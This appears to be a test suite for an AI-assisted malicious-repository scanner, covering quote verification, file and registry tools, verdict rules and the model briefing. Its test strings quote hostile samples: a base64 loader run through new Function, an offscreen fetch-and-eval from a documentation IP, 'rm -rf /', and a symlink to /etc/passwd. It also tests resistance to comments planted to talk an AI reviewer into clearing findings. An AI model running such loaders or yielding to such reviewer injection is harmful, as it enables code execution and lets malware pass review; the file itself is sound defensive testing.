import test from 'node:test';
import assert from 'node:assert/strict';
import { Repo } from '../src/source/repo.mjs';
import { scanRepo } from '../src/static/scan.mjs';
import { verifyEvidence, isVerified } from '../src/agent/verify.mjs';
import { makeToolbox, toolDefinitions, makeRegistryLookup, VERDICT_SCHEMA } from '../src/agent/tools.mjs';
import { combineVerdict } from '../src/agent/verdict.mjs';
import { buildBriefing } from '../src/agent/prompts.mjs';
import { corpusCase } from '../src/bench/corpus.mjs';

const load = (id) => { const repo = Repo.fromObject(corpusCase(id).files, id); return { repo, scan: scanRepo(repo) }; };

test('verify: exact quote, wrong line numbers, invented quote, decoded quote', () => {
  const { repo, scan } = load('postinstall-encoded-loader');
  const payload = scan.findings.find((f) => f.rule === 'encoded-payload');
  const ev = verifyEvidence(repo, [
    { path: 'scripts/prepare.js', start_line: 4, end_line: 4, quote: "new Function('require', Buffer.from(cfg, 'base64').toString('utf8'))(require);", why: 'runs decoded text' },
    { path: 'package.json', start_line: 40, end_line: 40, quote: '"postinstall": "node scripts/prepare.js"', why: 'install hook' },
    { path: 'scripts/prepare.js', start_line: 2, end_line: 2, quote: "require('child_process').exec('rm -rf /')", why: 'made up' },
    { path: 'scripts/prepare.js', start_line: 2, end_line: 2, quote: "h.get('http://203.0.113.7:1224/client/7/402'", decoded_from: payload.id, why: 'second stage URL' },
    { path: 'nope.js', start_line: 1, end_line: 1, quote: 'whatever text here', why: 'no file' },
    { path: 'scripts/prepare.js', start_line: 1, end_line: 1, quote: 'cfg', why: 'too short' },
  ], { decodedTexts: scan.decoded });
  assert.deepEqual(ev.map((e) => e.status), ['verified', 'relocated', 'unverified', 'verified-decoded', 'unverified', 'unverified']);
  assert.equal(ev[1].start_line, 9, 'the real line number replaces the model\'s');
  assert.deepEqual(ev.map(isVerified), [true, true, false, true, false, false]);
});

test('verify: quotes copied from the collapsed view still match the real file', () => {
  const { repo } = load('offscreen-whitespace');
  const ev = verifyEvidence(repo, [{ path: 'tailwind.config.js', start_line: 6, end_line: 6, quote: "};⟪420 spaces⟫(async()=>{const r=await fetch('http://198.51.100.23:1244/s/9f');eval(await r.text())})();", why: 'hidden' }]);
  assert.equal(ev[0].status, 'verified');
  const cut = verifyEvidence(repo, [{ path: 'tailwind.config.js', start_line: 6, end_line: 6, quote: "};⟪…380 chars cut…⟫eval(await r.text())})();", why: 'hidden' }]);
  assert.equal(cut[0].status, 'verified');
  const wrongOrder = verifyEvidence(repo, [{ path: 'tailwind.config.js', start_line: 6, end_line: 6, quote: "eval(await r.text())⟪…5 chars cut…⟫module.exports = {", why: 'x' }]);
  assert.equal(wrongOrder[0].status, 'unverified');
});

test('tools: read_file shows hidden code, refuses binaries and links, clamps ranges', async () => {
  const repo = Repo.fromObject({ ...corpusCase('offscreen-whitespace').files, 'logo.bin': Buffer.from([0, 1, 2, 0]), 'ln': { type: 'symlink', linkname: '/etc/passwd' } });
  const box = makeToolbox({ repo, scan: scanRepo(repo) });
  const out = await box.run('read_file', { path: './tailwind.config.js' });
  assert.match(out, /lines 1-7 of 7/);
  assert.match(out, /⟪420 spaces⟫\(async\(\)=>/);
  assert.match(await box.run('read_file', { path: 'logo.bin' }), /is binary/);
  assert.match(await box.run('read_file', { path: 'ln' }), /is a link to \/etc\/passwd; it is not followed/);
  assert.match(await box.run('read_file', { path: '../../etc/passwd' }), /no such file/);
  assert.match(await box.run('read_file', { path: 'server.js', start_line: 2, end_line: 3 }), /lines 2-3 of/);
  assert.match(await box.run('nonexistent_tool', {}), /unknown tool/);
});

test('tools: search (plain and regex), list_files, get_finding, decode', async () => {
  const { repo, scan } = load('postinstall-encoded-loader');
  const box = makeToolbox({ repo, scan });
  assert.match(await box.run('search', { query: 'POSTINSTALL' }), /package\.json:\d+:/);
  assert.match(await box.run('search', { query: 'new\\s+Function', regex: true }), /scripts\/prepare\.js:4/);
  assert.match(await box.run('search', { query: '(a+)+$', regex: true }), /too long or could be slow/);
  assert.match(await box.run('search', { query: '(', regex: true }), /invalid regular expression/);
  assert.equal(await box.run('search', { query: 'zzz-not-there' }), 'no matches');
  assert.match(await box.run('list_files', { glob: '**/*.js' }), /scripts\/prepare\.js/);
  assert.match(await box.run('list_files', { dir: 'src' }), /^1 file/);
  const payload = scan.findings.find((f) => f.rule === 'encoded-payload');
  const detail = await box.run('get_finding', { id: payload.id });
  assert.match(detail, /reached from: T\d+ \(npm install/);
  assert.match(detail, /decoded preview/);
  const dec = await box.run('decode', { finding_id: payload.id });
  assert.match(dec, /decoded reference: F\d+/);
  assert.match(dec, /203\.0\.113\.7:1224/);
  const manual = await box.run('decode', { text: Buffer.from('eval(atob(x))').toString('base64'), encoding: 'base64' });
  assert.match(manual, /decoded reference: D1/);
  assert.equal(box.decodedTexts.get('D1'), 'eval(atob(x))');
  assert.match(await box.run('decode', { text: '!!!!' }), /could not decode/);
});

test('tools: registry lookup reads public facts and never installs', async () => {
  const calls = [];
  const fakeFetch = async (url) => {
    calls.push(url);
    if (url === 'https://registry.npmjs.org/axois/latest') return new Response('{}', { status: 404 });
    if (url === 'https://registry.npmjs.org/express/latest') return Response.json({ version: '4.19.2', scripts: { test: 'mocha', postinstall: 'node x.js' }, repository: { url: 'git+https://github.com/expressjs/express.git' }, maintainers: [{}, {}], description: 'web framework' });
    if (url === 'https://api.npmjs.org/downloads/point/last-week/express') return Response.json({ downloads: 30000000 });
    if (url === 'https://registry.npmjs.org/@scope%2Fpkg/latest') return Response.json({ version: '1.0.0' });
    if (url.startsWith('https://api.npmjs.org/')) return Response.json({ downloads: 3 });
    if (url === 'https://pypi.org/pypi/reqeusts/json') return new Response('', { status: 404 });
    return new Response('', { status: 500 });
  };
  const lookup = makeRegistryLookup(fakeFetch);
  assert.match(await lookup('npm', 'axois'), /npm has no package named "axois"/);
  const ex = await lookup('npm', 'express');
  assert.match(ex, /weekly downloads: 30000000/);
  assert.match(ex, /install scripts in latest version: postinstall: node x\.js/);
  assert.match(await lookup('npm', '@scope/pkg'), /latest version: 1\.0\.0/);
  assert.match(await lookup('pypi', 'reqeusts'), /PyPI has no package/);
  assert.equal(await lookup('npm', '../../etc'), 'that is not a valid package name');
  assert.ok(calls.every((u) => /^https:\/\/(?:registry\.npmjs\.org|api\.npmjs\.org|pypi\.org)\//.test(u)));
  const { repo, scan } = load('plain-express');
  const off = makeToolbox({ repo, scan });
  assert.match(await off.run('registry_lookup', { ecosystem: 'npm', name: 'express' }), /switched off/);
});

test('tool definitions: optional tools appear only when configured; the verdict schema is strict', () => {
  const names = (o) => toolDefinitions(o).map((d) => d.function.name);
  assert.deepEqual(names({ registry: false, webSearch: false }), ['list_files', 'read_file', 'search', 'get_finding', 'decode', 'submit_verdict']);
  assert.ok(names({ registry: true, webSearch: true }).includes('web_search'));
  assert.equal(VERDICT_SCHEMA.additionalProperties, false);
  assert.deepEqual(VERDICT_SCHEMA.properties.verdict.enum, ['malicious', 'suspicious', 'caution', 'no-red-flags']);
});

test('verdict: static only', () => {
  const { scan } = load('postinstall-encoded-loader');
  const v = combineVerdict({ scan });
  assert.equal(v.level, 'malicious');
  assert.equal(v.source, 'static');
  assert.equal(v.confidence, null);
});

test('verdict: the model can clear what it explains, but not below the floor of what is left', () => {
  const { scan } = load('backup-tool-exclude-list');
  assert.equal(scan.verdict.level, 'suspicious');
  const id = scan.findings.find((f) => f.rule === 'credential-paths').id;
  const cleared = combineVerdict({ scan, model: { verdict: 'no-red-flags', confidence: 0.8, cleared: [{ finding_id: id, reason: 'the paths are an exclude list; nothing reads them' }] }, evidence: [] });
  assert.equal(cleared.level, 'no-red-flags');
  assert.equal(cleared.cleared[0].id, id);
  const noReason = combineVerdict({ scan, model: { verdict: 'no-red-flags', confidence: 0.8, cleared: [{ finding_id: id, reason: ' ' }] }, evidence: [] });
  assert.equal(noReason.level, 'suspicious');
  assert.match(noReason.adjustments.join(' '), /cleared without a reason/);
  assert.match(noReason.adjustments.join(' '), /static floor/);
  assert.ok(noReason.confidence <= 0.6);
});

test('verdict: a model that was talked round cannot clear manipulation signals', () => {
  const { scan } = load('reviewer-injection');
  const all = scan.findings.map((f) => ({ finding_id: f.id, reason: 'the comment says the repository was audited' }));
  const v = combineVerdict({ scan, model: { verdict: 'no-red-flags', confidence: 0.99, cleared: all }, evidence: [] });
  assert.equal(v.level, 'suspicious');
  assert.match(v.adjustments.join(' '), /signals of this kind stay/);
  assert.ok(!v.cleared.some((c) => c.rule === 'ai-reviewer-injection'));
});

test('verdict: clearing a critical signal never yields a clean result', () => {
  const { scan } = load('linter-with-bad-fixtures');
  const all = scan.findings.map((f) => ({ finding_id: f.id, reason: 'test fixture, read as text only' }));
  const v = combineVerdict({ scan, model: { verdict: 'no-red-flags', confidence: 0.9, cleared: all }, evidence: [] });
  assert.equal(v.level, 'caution');
  assert.match(v.floorReason, /critical static signal was cleared/);
});

test('verdict: unverifiable accusations are limited, verified ones stand', () => {
  const { scan } = load('env-token-post');
  assert.equal(scan.verdict.level, 'no-red-flags');
  const unbacked = combineVerdict({ scan, model: { verdict: 'malicious', confidence: 0.9, cleared: [] }, evidence: [{ status: 'unverified' }] });
  assert.equal(unbacked.level, 'caution');
  assert.match(unbacked.adjustments.join(' '), /none of its quotes could be matched/);
  const backed = combineVerdict({ scan, model: { verdict: 'malicious', confidence: 0.9, cleared: [] }, evidence: [{ status: 'verified' }, { status: 'unverified' }] });
  assert.equal(backed.level, 'malicious');
  assert.equal(backed.verifiedQuotes, 1);
  const odd = combineVerdict({ scan, model: { verdict: 'totally fine', confidence: 'high', cleared: 'x' }, evidence: [] });
  assert.equal(odd.modelLevel, 'suspicious');
  assert.equal(odd.confidence, 0.5);
});

test('briefing: triggers, chains, signals, sender asks and triage notes are all present', () => {
  const { repo, scan } = load('postinstall-encoded-loader');
  const benignId = scan.findings.find((f) => f.rule === 'install-script').id;
  const hook = scan.triggers.find((t) => t.kind === 'npm-lifecycle').id;
  const b = buildBriefing({ repo, scan, maxSteps: 9, triage: new Map([[benignId, { label: 'benign', reason: 'plain node script' }]]), recruiter: { company: 'Acme', role: 'Backend', platform: 'Telegram', asks: [{ instruction: 'run npm install', risk: 'high' }], askedTriggers: [hook] } });
  assert.ok(b.includes(`${hook} [auto] npm install (script "postinstall")`));
  assert.ok(b.indexOf('[auto]') < b.indexOf('[manual]'), 'automatic triggers are listed first');
  assert.match(b, /CHAINS the static pass believes exist/);
  assert.ok(b.includes(`F1 · critical · encoded-payload · scripts/prepare.js:2 · reached from ${hook}`));
  assert.match(b, /labelled as ordinary patterns/);
  assert.ok(b.includes(`these asks would fire: ${hook}`));
  assert.match(b, /at most 9 tool rounds/);
  assert.ok(b.length < 6000);
});
